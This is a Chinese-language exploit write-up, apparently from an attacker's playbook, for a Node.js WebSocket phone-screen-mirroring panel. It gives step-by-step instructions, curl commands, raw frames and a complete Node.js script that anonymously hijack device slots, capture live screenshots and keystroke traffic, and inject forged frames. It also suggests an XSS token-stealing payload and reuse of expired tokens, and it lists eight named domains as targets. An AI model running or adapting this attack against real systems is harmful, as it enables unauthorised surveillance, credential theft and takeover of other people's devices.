# WebSocket 设备角色零鉴权 → 任意设备槽位劫持 / 面板控制帧中间人

## 适用与原理
目标为 Node.js + `websocket` 自研服务（`/api/ws/`，常见于手机投屏/群控类面板），按 `itype` 分角色：

- `slr_panel`：面板端，`subc=join/out/ping/disag`，**必须**带 DB 内存在的 `token`，否则回 `{"type":"error","message":"cao ni ma"}`。
- `Slr_client`：设备端（安卓机），**完全无鉴权**。

源码（websocket-server.js，同模板 8 站 md5 一致）L116-160，设备分支：

```js
if (data.itype === "Slr_client") {
  ws.clientType = "phone";
  ws.phoneId = phoneId;
  ...
  if (data.subc === "ping") {
    const params = new URLSearchParams(data.msg);        // msg 整包落 DeviceStatus
    ...
    SolrMobs.set(pid, ws);                               // ← 匿名连接直接占住设备槽
    ws.deviceEmail = phoneInfo.user_email;
    DeviceStatus.set(pid, deviceData);
  }
}
```

L83-93 `tokenExists()` 只 `SELECT 1 FROM users WHERE token = ?`，不看 `token_expiration`：

```js
async function tokenExists(token) {
  const sql = `SELECT 1 FROM users WHERE token = ? LIMIT 1`;   // 无 token_expiration 条件
  const [rows] = await pool.query(sql, [String(token).trim()]);
  return rows && rows.length > 0;
}
```

结果：
1. 知道任意 phoneId（同目录 `mov_connect.txt` 匿名可读，单站 1.3 万~14 万条）即可 `SolrMobs.set(pid, 攻击者ws)`，面板下发帧按 `SolrMobs.get(phoneId)` 路由 → 全部落到攻击者手里（投屏图像、键控、手指轨迹、导航、锁屏、剪贴板、短信、文件）。
2. 设备上行帧由 `handleDeviceCommands` 转给 `SolrUsers.get(phoneId)` 的全套面板连接 → 攻击者可反向伪造设备帧/deviceinfo 污染面板。
3. 任意一个合法 token 可对任意 pid 操作；且过期 token 永久可用 → 拿到 token 即从中间人升级为主动控制。
4. 服务端 75s 无 ping 会清理，发 ping 前已把 `ws.clientType/phoneId` 写好，槽位可无限续期。

## 前置条件
- 目标可达，`/api/ws/` 允许 WebSocket 101。
- 一个处于活动期的 phoneId：`GET https://<域名>/api/ws/mov_connect.txt`（无需认证），行格式 `phoneId---账号---北京时间`，取末尾（最新）行。
- 直连源站（清 HTTP 代理）；证书多半不受信，需 `rejectUnauthorized:false`。

## 0) 取目标 pid
```bash
curl -k -sS --noproxy '*' https://TARGET/api/ws/mov_connect.txt -o mc.txt
wc -l mc.txt
tail -3 mc.txt
# 末行形如 271820795308407---shunli6---2026-11-04 01:44:37.762
PID=$(tail -1 mc.txt | cut -d- -f1)
awk -F'---' '{print $1}' mc.txt | sort -u | wc -l   # 唯一设备总数
```
154 KB~8.6 MB 属正常；404 说明该站不是这套模板或目录被改。

## 1) 建连（零 token）
原始握手（tls 直连，servername 必填）：
```
GET /api/ws/ HTTP/1.1
Host: TARGET_DOMAIN
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: <base64 16B random>
Sec-WebSocket-Version: 13
```
判据：`HTTP/1.1 101 Switching Protocols`。

## 2) 顶替设备槽并保持
客户端帧必须加掩码（0x81 | 0x80|len，4B mask，payload XOR）。每 4~5s 发一次：
```json
{"pid":"<pid>","itype":"Slr_client","subc":"ping","msg":"user_email=probe@x.com&phone_id=<pid>"}
```
`msg` 必须是 URL-encoded 的 query 串，且含 `phone_id`（缺失或空会被「设备 ping 缺少必要字段，拒绝注册」丢弃，`user_email` 由服务端自动补 `mail`）。

## 3) 判据
- 无 error 帧；
- 约 5~10 秒后开始收到真实操作员面板下行帧（这是真实流量，不是回显）：
```json
{"type":"out","pid":"<pid>"}
{"type":"screencomd","subc":"Screen","comdtype":"SM","imageClarity":"10"}
{"type":"screen","subc":"mov","poi":{"x":149,"y":312},"movetype":"0"}
{"type":"screen","subc":"L","lock":"1"}
{"type":"screen","subc":"nav","nav":"ho"}
```
`data` 字段是 base64 图片，落盘可直接看图 = 实时投屏成功。

- 服务端注册生效的独立对照：换自建 pid（如 `PROBE1DEV`）发一次 ping 后静默，约 75~120s 会收到服务端探针帧 `{"type":"connected","kdate":...}`。收到即证明匿名 ping 真写入了 SolrMobs/DeviceStatus，而不是只在本地循环。

## 4) 反向注入（设备→面板）
命中面板请求后按其语义回帧，服务端不校验来源，也无错误回显：
```json
{"type":"screen","pid":"<pid>","data":"<1x1 PNG b64>","wmob":1,"hmob":1}
{"type":"clipboard","pid":"<pid>","msg":"ARTEX-mitm-<pid>"}
{"type":"snap","pid":"<pid>","data":"<1x1 PNG b64>"}
```
1x1 PNG：`iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==`

`phoneInfo` 整包会被写进 DeviceStatus，可用带 `<img src=x onerror=...>` 的 `phone_name` 打面板 XSS 偷 token。

## 5) 主动控制（需 token）
用任意合法 token 以 `{"pid":"<任意pid>","itype":"slr_panel","subc":"join","token":"<token>","usercheck":"<账号>"}` 建连后即可下发 SM/SK/mov/L 等控制。
- `tokenExists` 不查 `token_expiration`，过期 token 依然 200 放行 → 无需当前会话。
- 任意 token 可操作任意 pid（面板方向不校验 pid 归属）。

## 失败常见原因
- **走了代理**：WS Upgrade 被代理丢弃/改写，拿不到 101 → `curl --noproxy '*'`，node 用 `tls.connect`。
- **pid 已离线**：Ping 仍能注册出 DeviceStatus，但收不到真实面板帧 → 从 mov_connect 末尾取最新的在线 pid。
- **帧未掩码 / 长度编码错**：服务端 JSON.parse 失败静默 return，无任何报错。
- **Host/SNI 不匹配**：servername 必须是域名，配合 `rejectUnauthorized:false`。
- **CDN 只转发页面**：加随机 query 或直接打源站 IP。
- 目录索引是空壳页（`window.location.href='https://localhost'`），文件名要猜；同目录 `web.config`/`websocket-server.js`/`error_log.txt` 可反推。

## 参考脚本（ws_device_claim.js）
```js
// claim N device slots anonymously and capture every frame routed to them
const tls = require('tls'), crypto = require('crypto'), fs = require('fs');
const host = process.argv[5] || 'SOURCE_IP', servername = process.argv[6] || 'TARGET_DOMAIN';
const pids = process.argv[2].split(',');
const DUR = Number(process.argv[3] || 150);
const TAG = process.argv[4] || 'x';

function frame(obj) {
  const p = Buffer.from(JSON.stringify(obj));
  const mask = crypto.randomBytes(4);
  let h;
  if (p.length < 126) h = Buffer.from([0x81, 0x80 | p.length]);
  else { h = Buffer.alloc(4); h[0] = 0x81; h[1] = 0x80 | 126; h.writeUInt16BE(p.length, 2); }
  const d = Buffer.alloc(p.length);
  for (let i = 0; i < p.length; i++) d[i] = p[i] ^ mask[i & 3];
  return Buffer.concat([h, mask, d]);
}

const files = {};
const t0 = Date.now();
function ts() { return ((Date.now() - t0) / 1000).toFixed(1) + 's'; }
function log(pid, s) { fs.appendFileSync(files[pid], ts() + ' ' + s + '\n'); }

function open(pid) {
  files[pid] = `claim_${TAG}_${pid}.log`;
  fs.writeFileSync(files[pid], '');
  const s = tls.connect({ host, port: 443, servername, rejectUnauthorized: false }, () => {
    s.write(`GET /api/ws/ HTTP/1.1\r\nHost: ${servername}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: ${crypto.randomBytes(16).toString('base64')}\r\nSec-WebSocket-Version: 13\r\nUser-Agent: Mozilla/5.0\r\n\r\n`);
  });
  let buf = Buffer.alloc(0), up = false;
  function ping() {
    if (!up) return;
    s.write(frame({ pid, itype: 'Slr_client', subc: 'ping', msg: 'user_email=probe@x.com&phone_id=' + pid }));
  }
  s.on('data', d => {
    buf = Buffer.concat([buf, d]);
    if (!up) { const i = buf.indexOf('\r\n\r\n'); if (i < 0) return; log(pid, '[hs] ' + buf.slice(0, i).toString().split('\r\n')[0]); buf = buf.slice(i + 4); up = true; ping(); setInterval(ping, 4000); return; }
    let off = 0;
    while (buf.length - off >= 2) {
      const op = buf[off] & 0x0f, len0 = buf[off + 1] & 0x7f;
      let st = 2, l = len0;
      if (len0 === 126) { if (buf.length - off < 4) break; l = buf.readUInt16BE(off + 2); st = 4; }
      else if (len0 === 127) { if (buf.length - off < 10) break; l = Number(buf.readBigUInt64BE(off + 2)); st = 10; }
      if (buf.length - off < st + l) break;
      const payload = buf.slice(off + st, off + st + l);
      if (op === 1 || op === 0) {
        try {
          const txt = payload.toString();
          const j = JSON.parse(txt);
          let desc = `[msg len${l}] ` + txt.slice(0, 300);
          if (['screen','screenshot','snap','thumb'].includes(j.type)) {
            const b64 = (j.data || '').replace(/^data:image\/\w+;base64,/, '');
            if (b64.length > 1000) {
              const fn = `cap_${TAG}_${pid}_${Date.now()}.b64`;
              fs.writeFileSync(fn, b64);
              desc += ` -> SAVED ${fn} b64len=${b64.length}`;
            }
          }
          log(pid, desc.slice(0, 500));
        } catch (e) { log(pid, `[msg len${l}] nonjson ` + payload.slice(0, 120).toString('hex')); }
      } else log(pid, `[op ${op} len${l}]`);
      off += st + l;
    }
    buf = buf.slice(off);
  });
  s.on('error', e => log(pid, 'ERR ' + e.message));
  return s;
}

const socks = pids.map(open);
setTimeout(() => { console.log('done'); socks.forEach(s => { try { s.destroy(); } catch {} }); process.exit(0); }, DUR * 1000);
```

批量跑 12~18 个 pid、间隔 4s、并发多轮可显著提高命中（单次 120s 命中 8 台 / 40+ 帧）。

## 影响
知道一个 phoneId 即可抢占槽位把操作员的投屏画面、键击、手势轨迹全部引流，并可回注伪造画面；结合 token 缺陷可升级为对全部设备的主动控制。原设备仍在线时是「谁后 ping 谁占槽」，操作员侧表现为画面卡住/黑屏，可长期静默。

## 关联条目
- `apache-hosting-iis-webconfig-requestfiltering-js-ineffective`（id 542）：同模板 `/api/ws/` 目录匿名可读，取源码/AES key/mov_connect/error_log；本源文件 L83-93、L116-160 即从那儿取到。
- 同模板已知部署：shunlipingan.name / dsfc8989.name / dabao666.name / hetianxia.name / dongfangshuye.name / zhangzi888.name / money888.name / ff8861885.name，源码 md5 相同，利用方式通用，只需换域名与 pid 来源。